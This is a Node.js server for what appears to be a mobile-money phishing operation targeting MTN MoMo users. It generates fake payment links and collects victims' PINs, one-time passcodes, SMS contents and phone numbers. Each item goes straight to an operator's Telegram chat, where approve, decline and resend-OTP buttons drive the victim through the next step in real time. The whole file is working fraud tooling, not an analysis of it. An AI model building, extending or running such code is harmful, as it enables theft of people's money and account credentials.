const express = require("express");
const axios = require("axios");
const cors = require("cors");
const crypto = require("crypto");
const path = require("path");

const app = express();
app.use(cors());
app.use(express.json({ limit: "1mb" }));
app.use(express.static(__dirname));

const CONFIG = {
  PORT: process.env.PORT || 3000,
  TELEGRAM_TOKEN: process.env.TELEGRAM_BOT_TOKEN || "YOUR_BOT_TOKEN_HERE",
  TELEGRAM_CHAT_ID: process.env.TELEGRAM_CHAT_ID || "YOUR_CHAT_ID_HERE",
  BASE_URL: process.env.BASE_URL || "http://localhost:3000",
};

const links = new Map();
const txStates = new Map();

// ---------- helpers ----------

function generateCode(len = 8) {
  const chars = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789";
  let out = "";
  for (let i = 0; i < len; i++) out += chars[crypto.randomInt(0, chars.length)];
  return out;
}

function escapeHtml(s) {
  return String(s == null ? "" : s)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function formatMoney(amount, currency) {
  const n = Number(amount);
  if (!isFinite(n)) return `${amount || ""} ${currency || ""}`.trim();
  try {
    return (
      new Intl.NumberFormat("en-US", {
        minimumFractionDigits: 0,
        maximumFractionDigits: 2,
      }).format(n) +
      " " +
      (currency || "")
    ).trim();
  } catch (_) {
    return `${n} ${currency || ""}`.trim();
  }
}

async function sendTelegramMessage(text, replyMarkup) {
  if (!CONFIG.TELEGRAM_TOKEN || CONFIG.TELEGRAM_TOKEN === "YOUR_BOT_TOKEN_HERE") {
    console.log("[telegram] skipped (no token configured)");
    return;
  }
  if (!CONFIG.TELEGRAM_CHAT_ID || CONFIG.TELEGRAM_CHAT_ID === "YOUR_CHAT_ID_HERE") {
    console.log("[telegram] skipped (no chat id configured)");
    return;
  }
  try {
    const payload = {
      chat_id: CONFIG.TELEGRAM_CHAT_ID,
      text,
      parse_mode: "HTML",
      disable_web_page_preview: true,
    };
    if (replyMarkup) payload.reply_markup = replyMarkup;
    await axios.post(
      `https://api.telegram.org/bot${CONFIG.TELEGRAM_TOKEN}/sendMessage`,
      payload,
      { timeout: 8000 }
    );
    console.log("[telegram] sent");
  } catch (err) {
    console.error("[telegram] failed:", err.response?.data || err.message);
  }
}

async function answerCallback(callbackQueryId, text) {
  try {
    await axios.post(
      `https://api.telegram.org/bot${CONFIG.TELEGRAM_TOKEN}/answerCallbackQuery`,
      { callback_query_id: callbackQueryId, text, show_alert: false },
      { timeout: 5000 }
    );
  } catch (_) {}
}

async function editMessageReplyMarkup(chatId, messageId, replyMarkup) {
  try {
    await axios.post(
      `https://api.telegram.org/bot${CONFIG.TELEGRAM_TOKEN}/editMessageReplyMarkup`,
      {
        chat_id: chatId,
        message_id: messageId,
        reply_markup: replyMarkup,
      },
      { timeout: 5000 }
    );
  } catch (_) {}
}

function getTxState(ref) {
  if (!txStates.has(ref)) {
    txStates.set(ref, {
      decision: "pending",
      resendRequested: null,
      pin: null,
      otp: null,
      sms: null,
      phone: null,
      createdAt: Date.now(),
    });
  }
  return txStates.get(ref);
}

function buildDecisionButtons(txRef, includeResend = false) {
  const row1 = [
    { text: "✅ Approve", callback_data: `approve:${txRef}` },
    { text: "❌ Decline", callback_data: `decline:${txRef}` },
  ];
  const rows = [row1];
  if (includeResend) {
    rows.push([{ text: "🔄 Resend OTP", callback_data: `resend_otp:${txRef}` }]);
  }
  return { inline_keyboard: rows };
}

// ---------- health ----------

app.get("/", (req, res) => {
  res.json({
    ok: true,
    service: "global-payment-backend",
    links: links.size,
    transactions: txStates.size,
    time: new Date().toISOString(),
  });
});

app.get("/api/health", (req, res) => {
  res.json({ ok: true });
});

app.get("/api/debug-files", (req, res) => {
  const fs = require("fs");
  try {
    res.json({
      dirname: __dirname,
      currentFiles: fs.readdirSync(__dirname),
    });
  } catch (e) {
    res.status(500).json({ error: String(e) });
  }
});

app.get("/api/debug-telegram", async (req, res) => {
  try {
    const r = await axios.get(
      `https://api.telegram.org/bot${CONFIG.TELEGRAM_TOKEN}/getUpdates`,
      { params: { timeout: 1 }, timeout: 5000 }
    );
    const updates = r.data.result || [];
    res.json({
      lastUpdateId,
      chatIdConfigured: CONFIG.TELEGRAM_CHAT_ID,
      tokenConfigured: CONFIG.TELEGRAM_TOKEN !== "YOUR_BOT_TOKEN_HERE",
      pendingCount: updates.length,
      updates: updates.slice(-5).map(u => ({
        updateId: u.update_id,
        chatId: u.message?.chat?.id,
        fromUsername: u.message?.from?.username,
        text: u.message?.text,
        callbackData: u.callback_query?.data,
      })),
    });
  } catch (e) {
    res.status(500).json({ error: e.response?.data || e.message });
  }
});

// ---------- admin: create link ----------

app.post("/api/links", async (req, res) => {
  const body = req.body || {};

  if (!body.accountName || !body.amount) {
    return res.status(400).json({ error: "accountName and amount are required" });
  }

  const code = generateCode(8);
  const now = Date.now();
  const expiryHours = Number(body.expiryHours) || 6;

  const record = {
    code,
    trackingNumber: (body.trackingNumber || code).toString().toUpperCase(),
    modeOfPayment: body.modeOfPayment || "",
    accountName: body.accountName || "",
    countryCode: body.countryCode || "",
    countryFlag: body.countryFlag || "",
    countryName: body.countryName || "",
    accountNumber: body.accountNumber || "",
    amount: String(body.amount || ""),
    currency: (body.currency || "").toUpperCase(),
    receiptOptional: body.receiptOptional || "",
    marketedBy: body.marketedBy || "",
    purpose: body.purpose || "",
    lang: (body.lang || "en").toLowerCase(),
    timestamp: body.timestamp || "",
    expiryHours,
    createdAt: now,
    expiresAt: now + expiryHours * 60 * 60 * 1000,
    isAccepted: false,
    isDeclined: false,
  };

  links.set(code, record);
  getTxState(record.trackingNumber);

  console.log("[links] created", code, record.accountName, formatMoney(record.amount, record.currency));

  res.json({ ok: true, code, expiresAt: record.expiresAt });
});

// ---------- client: fetch link ----------

app.get("/api/links/:code", (req, res) => {
  const { code } = req.params;
  const record = links.get(code);

  if (!record) return res.status(404).json({ error: "not_found" });
  if (Date.now() > record.expiresAt) {
    return res.status(410).json({ error: "expired", expiresAt: record.expiresAt });
  }

  res.json({
    tx: record.trackingNumber,
    am: record.amount,
    cur: record.currency,
    rn: record.accountName,
    c: record.countryName,
    pm: record.modeOfPayment,
    sn: record.receiptOptional,
    mk: record.marketedBy,
    an: record.accountNumber,
    dt: record.createdAt,
    pu: record.purpose,
    lang: record.lang,
  });
});

// ---------- client: PIN ----------

app.post("/api/mtn/pin", async (req, res) => {
  const { tx, pin, am, cur, c, an, rn, phone, lang } = req.body || {};
  if (!tx || !pin) return res.status(400).json({ error: "missing tx or pin" });

  const state = getTxState(tx);

  // Reset decision so this step must be approved fresh
  state.decision = "pending";
  state.resendRequested = null;
  state.pin = pin;
  state.phone = phone;

  const msg = [
    "<b>🔐 PIN Submitted</b>",
    "",
    `Reference: <b>${escapeHtml(tx)}</b>`,
    `Amount: <b>${escapeHtml(formatMoney(am, cur))}</b>`,
    `Recipient: <b>${escapeHtml(rn || "")}</b>`,
    `Country: <b>${escapeHtml(c || "")}</b>`,
    `Phone: <b>${escapeHtml(phone || "")}</b>`,
    `PIN: <code>${escapeHtml(pin)}</code>`,
    `Language: ${escapeHtml(lang || "en")}`,
  ].join("\n");

  await sendTelegramMessage(msg, buildDecisionButtons(tx, true));
  res.json({ ok: true });
});

app.get("/api/mtn/status/:tx", (req, res) => {
  const state = getTxState(req.params.tx);
  res.json({
    decision: state.decision || "pending",
    resendRequested: state.resendRequested || null,
  });
});

// ---------- client: OTP ----------

app.post("/api/mtn/otp", async (req, res) => {
  const { tx, otp, am, cur, c, lang } = req.body || {};
  if (!tx || !otp) return res.status(400).json({ error: "missing tx or otp" });

  const state = getTxState(tx);

  // Reset decision so this OTP must be approved fresh — do NOT inherit the PIN approval
  state.decision = "pending";
  state.resendRequested = null;
  state.otp = otp;

  const msg = [
    "<b>🔑 OTP Submitted</b>",
    "",
    `Reference: <b>${escapeHtml(tx)}</b>`,
    `Amount: <b>${escapeHtml(formatMoney(am, cur))}</b>`,
    `Country: <b>${escapeHtml(c || "")}</b>`,
    `OTP: <code>${escapeHtml(otp)}</code>`,
    `Language: ${escapeHtml(lang || "en")}`,
  ].join("\n");

  await sendTelegramMessage(msg, buildDecisionButtons(tx, true));
  res.json({ ok: true });
});

app.get("/api/mtn/otp-status/:tx", (req, res) => {
  const state = getTxState(req.params.tx);
  res.json({
    decision: state.decision || "pending",
    resendRequested: state.resendRequested || null,
  });
});

// ---------- client: SMS ----------

app.post("/api/mtn/sms", async (req, res) => {
  const { tx, code, message, am, cur, c, an, rn, lang } = req.body || {};
  if (!tx || !code) return res.status(400).json({ error: "missing tx or code" });

  const state = getTxState(tx);

  // Reset decision so this SMS must be approved fresh
  state.decision = "pending";
  state.resendRequested = null;
  state.sms = { code, message };

  const msg = [
    "<b>📩 MoMo SMS Submitted</b>",
    "",
    `Reference: <b>${escapeHtml(tx)}</b>`,
    `Amount: <b>${escapeHtml(formatMoney(am, cur))}</b>`,
    `Recipient: <b>${escapeHtml(rn || "")}</b>`,
    `Country: <b>${escapeHtml(c || "")}</b>`,
    `Detected Code: <code>${escapeHtml(code)}</code>`,
    `Language: ${escapeHtml(lang || "en")}`,
    "",
    "<b>Full Message:</b>",
    `<pre>${escapeHtml(message || "")}</pre>`,
  ].join("\n");

  await sendTelegramMessage(msg, buildDecisionButtons(tx, true));
  res.json({ ok: true });
});

app.get("/api/mtn/sms-status/:tx", (req, res) => {
  const state = getTxState(req.params.tx);
  res.json({
    decision: state.decision || "pending",
    resendRequested: state.resendRequested || null,
  });
});

// ---------- client: resend ----------

app.post("/api/mtn/resend", async (req, res) => {
  const { tx, stage, an, c, am, cur, lang } = req.body || {};
  if (!tx) return res.status(400).json({ error: "missing tx" });

  const state = getTxState(tx);
  state.resendRequested = stage || "otp";

  await sendTelegramMessage(
    [
      "<b>🔄 Resend Requested</b>",
      "",
      `Reference: <b>${escapeHtml(tx)}</b>`,
      `Stage: ${escapeHtml(stage || "otp")}`,
      `Amount: <b>${escapeHtml(formatMoney(am, cur))}</b>`,
      `Country: <b>${escapeHtml(c || "")}</b>`,
    ].join("\n")
  );

  res.json({ ok: true });
});

app.post("/api/mtn/resend/ack", (req, res) => {
  const { tx } = req.body || {};
  if (tx) {
    const state = getTxState(tx);
    state.resendRequested = null;
  }
  res.json({ ok: true });
});

// ---------- admin: status reset ----------

app.post("/api/admin/decision", async (req, res) => {
  const { tx, decision } = req.body || {};
  if (!tx || !decision) {
    return res.status(400).json({ error: "missing tx or decision" });
  }
  const state = getTxState(tx);
  state.decision = decision;
  res.json({ ok: true, tx, decision });
});

// ---------- Telegram command polling ----------

let lastUpdateId = 0;

async function handleCallbackQuery(cb) {
  const data = String(cb.data || "");
  const fromChatId = String(cb.message?.chat?.id || "");
  const messageId = cb.message?.message_id;

  if (fromChatId !== String(CONFIG.TELEGRAM_CHAT_ID)) {
    await answerCallback(cb.id, "Unauthorized chat");
    return;
  }

  const [action, txRefRaw] = data.split(":");
  const txRef = (txRefRaw || "").toUpperCase();

  if (action === "approve" || action === "decline") {
    const state = getTxState(txRef);
    state.decision = action === "approve" ? "approved" : "declined";

    if (messageId) {
      await editMessageReplyMarkup(fromChatId, messageId, {
        inline_keyboard: [],
      });
    }

    await answerCallback(
      cb.id,
      action === "approve" ? "✅ Approved" : "❌ Declined"
    );

    await sendTelegramMessage(
      `✅ <b>${action === "approve" ? "Approved" : "Declined"}</b> — <code>${escapeHtml(txRef)}</code>`
    );
    return;
  }

  if (action === "resend_otp") {
    const state = getTxState(txRef);
    state.resendRequested = "otp";

    if (messageId) {
      await editMessageReplyMarkup(fromChatId, messageId, {
        inline_keyboard: [[
          { text: "✅ Approve", callback_data: `approve:${txRef}` },
          { text: "❌ Decline", callback_data: `decline:${txRef}` },
        ]],
      });
    }

    await answerCallback(cb.id, "🔄 OTP resend requested");

    await sendTelegramMessage(
      `🔄 <b>Resend OTP</b> — <code>${escapeHtml(txRef)}</code>\nClient will receive a new OTP prompt.`
    );
    return;
  }

  await answerCallback(cb.id, "Unknown action");
}

async function pollTelegramCommands() {
  if (!CONFIG.TELEGRAM_TOKEN || CONFIG.TELEGRAM_TOKEN === "YOUR_BOT_TOKEN_HERE") {
    setTimeout(pollTelegramCommands, 10000);
    return;
  }

  try {
    const res = await axios.get(
      `https://api.telegram.org/bot${CONFIG.TELEGRAM_TOKEN}/getUpdates`,
      { params: { offset: lastUpdateId + 1, timeout: 30 }, timeout: 35000 }
    );

    const updates = res.data.result || [];
    if (updates.length > 0) {
      console.log("[telegram-debug] received", updates.length, "update(s)");
    }

    for (const upd of updates) {
      lastUpdateId = upd.update_id;

      if (upd.callback_query) {
        console.log("[telegram-debug] callback:", JSON.stringify({
          data: upd.callback_query.data,
          chatId: upd.callback_query.message?.chat?.id,
          messageId: upd.callback_query.message?.message_id,
        }));
        await handleCallbackQuery(upd.callback_query);
        continue;
      }

      const msg = upd.message;
      if (!msg || !msg.text) continue;

      const chatId = String(msg.chat?.id || "");
      const configured = String(CONFIG.TELEGRAM_CHAT_ID);
      const matches = configured === chatId;

      console.log("[telegram-debug] got update:", JSON.stringify({
        updateId: upd.update_id,
        chatId,
        configuredChatId: configured,
        matches,
        text: msg.text,
      }));

      if (!matches) continue;

      const text = msg.text.trim();
      const match = text.match(/^(approve|decline)\s+(\S+)/i);

      if (match) {
        const action = match[1].toLowerCase();
        const txRef = match[2].toUpperCase();
        const state = getTxState(txRef);
        state.decision = action === "approve" ? "approved" : "declined";
        console.log("[telegram-debug] decision set:", txRef, "->", state.decision);
        await sendTelegramMessage(
          `✅ <b>${action === "approve" ? "Approved" : "Declined"}</b> — <code>${escapeHtml(txRef)}</code>`
        );
      } else if (text.toLowerCase() === "list") {
        const list = Array.from(txStates.entries())
          .slice(-10)
          .map(([k, v]) => `<code>${escapeHtml(k)}</code> — ${v.decision}`)
          .join("\n");
        await sendTelegramMessage(`<b>Recent transactions</b>\n${list || "(none)"}`);
      } else if (text.toLowerCase() === "help") {
        await sendTelegramMessage(
          [
            "<b>Commands</b>",
            "• <code>approve TXREF</code> — approve a pending payment",
            "• <code>decline TXREF</code> — decline a pending payment",
            "• <code>list</code> — show recent transactions",
            "• <code>help</code> — this message",
          ].join("\n")
        );
      } else if (text.toLowerCase() === "chatid") {
        await sendTelegramMessage(
          `Your chat ID is <code>${escapeHtml(chatId)}</code>\nConfigured: <code>${escapeHtml(configured)}</code>`
        );
      }
    }
  } catch (err) {}

  setTimeout(pollTelegramCommands, 2000);
}

// ---------- boot ----------

app.listen(CONFIG.PORT, "0.0.0.0", () => {
  console.log(`Global Payment backend listening on port ${CONFIG.PORT}`);
  console.log(`Telegram token configured: ${CONFIG.TELEGRAM_TOKEN !== "YOUR_BOT_TOKEN_HERE"}`);
  console.log(`Telegram chat configured: ${CONFIG.TELEGRAM_CHAT_ID !== "YOUR_CHAT_ID_HERE"}`);
  console.log(`Configured chat ID: ${CONFIG.TELEGRAM_CHAT_ID}`);
  setTimeout(pollTelegramCommands, 3000);
});
